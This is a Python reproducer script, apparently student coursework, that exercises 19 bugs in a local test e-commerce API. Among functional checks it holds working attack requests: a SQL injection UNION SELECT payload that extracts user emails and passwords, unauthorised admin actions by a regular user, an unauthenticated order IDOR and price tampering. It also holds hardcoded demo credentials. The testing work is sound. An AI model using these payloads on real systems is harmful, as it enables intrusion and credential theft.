#!/usr/bin/env python3
"""
Standalone live reproducer for all 19 Genuine SUT Bugs (BUG-M3-01 .. BUG-M3-19)
discovered by Member M3 (Student ID: 23120199) on EShop SUT (http://localhost:3000).
Every HTTP request automatically carries header X-Student-Id: 23120199.
"""

from __future__ import annotations

import json
import time
import urllib.error
import urllib.parse
import urllib.request

BASE_URL = "http://localhost:3000"
STUDENT_ID = "23120199"


def http_req(method: str, path: str, body: object = None, token: str | None = None) -> tuple[int, str, dict]:
    headers = {"X-Student-Id": STUDENT_ID}
    data = None
    if body is not None:
        headers["Content-Type"] = "application/json"
        raw = body if isinstance(body, str) else json.dumps(body, ensure_ascii=False)
        data = raw.encode("utf-8")
    if token:
        headers["Authorization"] = f"Bearer {token}"

    req = urllib.request.Request(f"{BASE_URL}{path}", data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            txt = resp.read().decode("utf-8", errors="replace")
            try:
                js = json.loads(txt)
            except Exception:
                js = {}
            return resp.status, txt, js
    except urllib.error.HTTPError as e:
        txt = e.read().decode("utf-8", errors="replace")
        try:
            js = json.loads(txt)
        except Exception:
            js = {}
        return e.code, txt, js


def main() -> None:
    print(f"=== Reproducing 19 Genuine EShop SUT Bugs (X-Student-Id: {STUDENT_ID}) ===\n")
    _, _, adm = http_req("POST", "/api/login", {"email": "admin@eshop.com", "password": "Admin123!"})
    _, _, usr = http_req("POST", "/api/login", {"email": "test@eshop.com", "password": "Test1234!"})
    admin_tok, user_tok = adm["token"], usr["token"]

    results = []

    # BUG-M3-01: SQL Injection UNION SELECT
    st, txt, _ = http_req("GET", "/api/products?search=" + urllib.parse.quote("zz' UNION SELECT 1,email,password,4,5,6 FROM users--"))
    results.append(("BUG-M3-01", "Admin123!" in txt, f"HTTP {st}, leaked plaintext password={'Admin123!' in txt}"))

    # BUG-M3-02: Unescaped % and _ wildcards in LIKE
    st1, _, js1 = http_req("GET", "/api/products?search=%25")
    st2, _, js2 = http_req("GET", "/api/products?search=iPhone_15")
    results.append(("BUG-M3-02", len(js1) >= 5 and len(js2) >= 1, f"'%' returned {len(js1)} items; 'iPhone_15' returned {len(js2)} item(s)"))

    # BUG-M3-03: Vietnamese uppercase & Unicode NFD mismatch
    _, _, js_up = http_req("GET", "/api/products?search=" + urllib.parse.quote("BÀN PHÍM"))
    _, _, js_nfd = http_req("GET", "/api/products?search=Ba%CC%80n%20phi%CC%81m")
    results.append(("BUG-M3-03", js_up == [] and js_nfd == [], f"Uppercase='BÀN PHÍM'->{js_up}, NFD->{js_nfd}"))

    # BUG-M3-04: Non-atomic CSV batch import
    http_req("POST", "/api/admin/import-products", {
        "products": [
            {"name": "ReproLeakProd04", "price": 100000, "description": "Valid", "imageUrl": "", "category_id": 1},
            {"name": "", "price": -10, "description": "Invalid", "imageUrl": "", "category_id": 1},
        ]
    }, admin_tok)
    _, _, leaked = http_req("GET", "/api/products?search=ReproLeakProd04")
    for p in leaked:
        http_req("DELETE", f"/api/products/{p['id']}", token=admin_tok)
    results.append(("BUG-M3-04", len(leaked) > 0, f"Partial batch inserted {len(leaked)} row(s) despite error"))

    # BUG-M3-05: Missing auth/RBAC on POST/DELETE /api/products
    st_p, _, js_p = http_req("POST", "/api/products", {"name": "UnauthProd05", "price": 50000, "description": "", "imageUrl": "", "category_id": 1}, user_tok)
    st_d, _, _ = http_req("DELETE", f"/api/products/{js_p.get('id', 99999)}", token=user_tok)
    results.append(("BUG-M3-05", st_p == 200 and st_d == 200, f"Regular user POST={st_p}, DELETE={st_d} (expected 403)"))

    # BUG-M3-06: Price tampering & string in INTEGER total_amount
    http_req("POST", "/api/cart", {"id": 3, "name": "MacBook Pro M3", "price": 1000, "quantity": 1}, user_tok)
    _, _, co6 = http_req("POST", "/api/checkout", {"total_amount": "bon_trieu_dong", "shipping_address": "123 Le Loi"}, user_tok)
    _, _, ord6 = http_req("GET", f"/api/orders/{co6.get('orderId')}")
    results.append(("BUG-M3-06", ord6.get("total_amount") == "bon_trieu_dong", f"Persisted total_amount={ord6.get('total_amount')!r} for 45M MacBook"))

    # BUG-M3-07: Empty cart checkout & cart never cleared
    u7_mail = f"repro7_{int(time.time()*1000)}@eshop.com"
    http_req("POST", "/api/register", {"name": "U7", "email": u7_mail, "password": "User1234!"})
    _, _, u7_log = http_req("POST", "/api/login", {"email": u7_mail, "password": "User1234!"})
    st_empty, _, _ = http_req("POST", "/api/checkout", {"total_amount": 100000, "shipping_address": "Empty Cart"}, u7_log["token"])
    results.append(("BUG-M3-07", st_empty == 200, f"Empty cart checkout returned HTTP {st_empty} (expected 400)"))

    # BUG-M3-08: Missing shipping_address validation
    st8, _, _ = http_req("POST", "/api/checkout", {"total_amount": 4000000, "shipping_address": ""}, user_tok)
    results.append(("BUG-M3-08", st8 == 200, f"Empty shipping_address '' returned HTTP {st8} (expected 400)"))

    # BUG-M3-09: Duplicate cart items not merged
    u9_mail = f"repro9_{int(time.time()*1000)}@eshop.com"
    http_req("POST", "/api/register", {"name": "U9", "email": u9_mail, "password": "User1234!"})
    _, _, u9_log = http_req("POST", "/api/login", {"email": u9_mail, "password": "User1234!"})
    http_req("POST", "/api/cart", {"id": 5, "name": "Keychron Q1", "price": 4000000, "quantity": 1}, u9_log["token"])
    http_req("POST", "/api/cart", {"id": 5, "name": "Keychron Q1", "price": 4000000, "quantity": 2}, u9_log["token"])
    _, _, cart9 = http_req("GET", "/api/cart", token=u9_log["token"])
    results.append(("BUG-M3-09", len(cart9) == 2, f"Duplicate product created {len(cart9)} separate array lines (expected 1 merged)"))

    # BUG-M3-10: Invalid order state transitions (canceled -> delivered)
    _, _, co10 = http_req("POST", "/api/checkout", {"total_amount": 4000000, "shipping_address": "State Bug"}, user_tok)
    oid10 = co10["orderId"]
    http_req("PUT", f"/api/orders/{oid10}/cancel", token=user_tok)
    st10, _, _ = http_req("PUT", f"/api/admin/orders/{oid10}/status", {"status": "delivered"}, admin_tok)
    results.append(("BUG-M3-10", st10 == 200, f"Transition canceled -> delivered returned HTTP {st10} (expected 400)"))

    # BUG-M3-11: Unauthenticated IDOR on GET /api/orders/:id
    st11, _, ord11 = http_req("GET", f"/api/orders/{oid10}", token=None)
    results.append(("BUG-M3-11", st11 == 200 and "shipping_address" in ord11, f"Unauthenticated GET /api/orders/{oid10} returned HTTP {st11}"))

    # BUG-M3-12: Broken Admin RBAC on coupons
    st12, _, js12 = http_req("POST", "/api/admin/coupons", {
        "code": "REPRO_RBAC12", "type": "percent", "discount_value": 100,
        "min_order_amount": 0, "expired_at": "2099-12-31", "max_uses_per_user": 1
    }, user_tok)
    if js12.get("id"):
        http_req("DELETE", f"/api/admin/coupons/{js12['id']}", token=admin_tok)
    results.append(("BUG-M3-12", st12 == 200, f"Regular user POST /api/admin/coupons returned HTTP {st12} (expected 403)"))

    # BUG-M3-13: Missing coupon input validation & 500 SQLITE_CONSTRAINT
    st13a, _, js13a = http_req("POST", "/api/admin/coupons", {"code": "REPRO_PARTIAL13", "type": "bogus"}, admin_tok)
    if js13a.get("id"):
        http_req("DELETE", f"/api/admin/coupons/{js13a['id']}", token=admin_tok)
    st13b, txt13b, _ = http_req("POST", "/api/admin/coupons", {
        "code": "SAVE10", "type": "percent", "discount_value": 10,
        "min_order_amount": 100000, "expired_at": "2099-12-31", "max_uses_per_user": 1
    }, admin_tok)
    results.append(("BUG-M3-13", st13a == 200 and st13b == 500, f"Invalid coupon HTTP {st13a}; duplicate SAVE10 HTTP {st13b} ({'SQLITE_CONSTRAINT' in txt13b})"))

    # BUG-M3-14: DELETE non-existent / negative ID returns 200 OK
    st14, _, _ = http_req("DELETE", "/api/admin/coupons/-1", token=admin_tok)
    results.append(("BUG-M3-14", st14 == 200, f"DELETE /api/admin/coupons/-1 returned HTTP {st14} (expected 400/404)"))

    # BUG-M3-15: Broken percent formula & off-by-one min_order_amount
    _, _, c15 = http_req("POST", "/api/admin/coupons", {
        "code": "REPRO_PCT15", "type": "percent", "discount_value": 20,
        "min_order_amount": 300000, "expired_at": "2099-12-31", "max_uses_per_user": 5
    }, admin_tok)
    _, _, app15 = http_req("POST", "/api/apply-coupon", {"code": "REPRO_PCT15", "total_amount": 500000, "user_id": 2}, user_tok)
    st15_eq, _, _ = http_req("POST", "/api/apply-coupon", {"code": "REPRO_PCT15", "total_amount": 300000, "user_id": 2}, user_tok)
    if c15.get("id"):
        http_req("DELETE", f"/api/admin/coupons/{c15['id']}", token=admin_tok)
    results.append(("BUG-M3-15", app15.get("final_amount") == 10000000 and st15_eq == 400, f"20% off 500k -> final={app15.get('final_amount')}; exact min 300k -> HTTP {st15_eq}"))

    # BUG-M3-16: Unauthenticated apply-coupon & user_id spoofing
    st16, _, _ = http_req("POST", "/api/apply-coupon", {"code": "VIP100", "total_amount": 500000, "user_id": 9999}, token=None)
    results.append(("BUG-M3-16", st16 == 200, f"Unauthenticated POST /api/apply-coupon user_id=9999 returned HTTP {st16} (expected 401)"))

    # BUG-M3-17: Even product ID price mutated to string on GET /api/products/:id
    _, _, prod2 = http_req("GET", "/api/products/2")
    results.append(("BUG-M3-17", isinstance(prod2.get("price"), str), f"GET /api/products/2 returned price={prod2.get('price')!r} (type={type(prod2.get('price')).__name__})"))

    # BUG-M3-18: Deleted user stale JWT creates orphan order
    u18_mail = f"repro18_{int(time.time()*1000)}@eshop.com"
    _, _, r18 = http_req("POST", "/api/register", {"name": "Del18", "email": u18_mail, "password": "User1234!"})
    _, _, l18 = http_req("POST", "/api/login", {"email": u18_mail, "password": "User1234!"})
    http_req("DELETE", f"/api/admin/users/{r18['id']}", token=admin_tok)
    st18, _, _ = http_req("POST", "/api/checkout", {"total_amount": 4000000, "shipping_address": "Orphan"}, l18["token"])
    results.append(("BUG-M3-18", st18 == 200, f"Deleted user stale JWT POST /api/checkout returned HTTP {st18} (expected 401/403/404)"))

    # BUG-M3-19: Orphan coupon_usage inserted for non-existent coupon_id
    st19, _, _ = http_req("POST", "/api/coupon-usage", {"coupon_id": 999999}, user_tok)
    results.append(("BUG-M3-19", st19 == 200, f"POST /api/coupon-usage coupon_id=999999 returned HTTP {st19} (expected 400/404)"))

    repro_cnt = 0
    for bug_id, hit, detail in results:
        tag = "[REPRODUCED]" if hit else "[NOT HIT]"
        if hit:
            repro_cnt += 1
        print(f"{tag:13s} {bug_id}: {detail}")
    print(f"\nSummary: {repro_cnt}/{len(results)} genuine bugs actively reproduced on {BASE_URL}.")


if __name__ == "__main__":
    main()
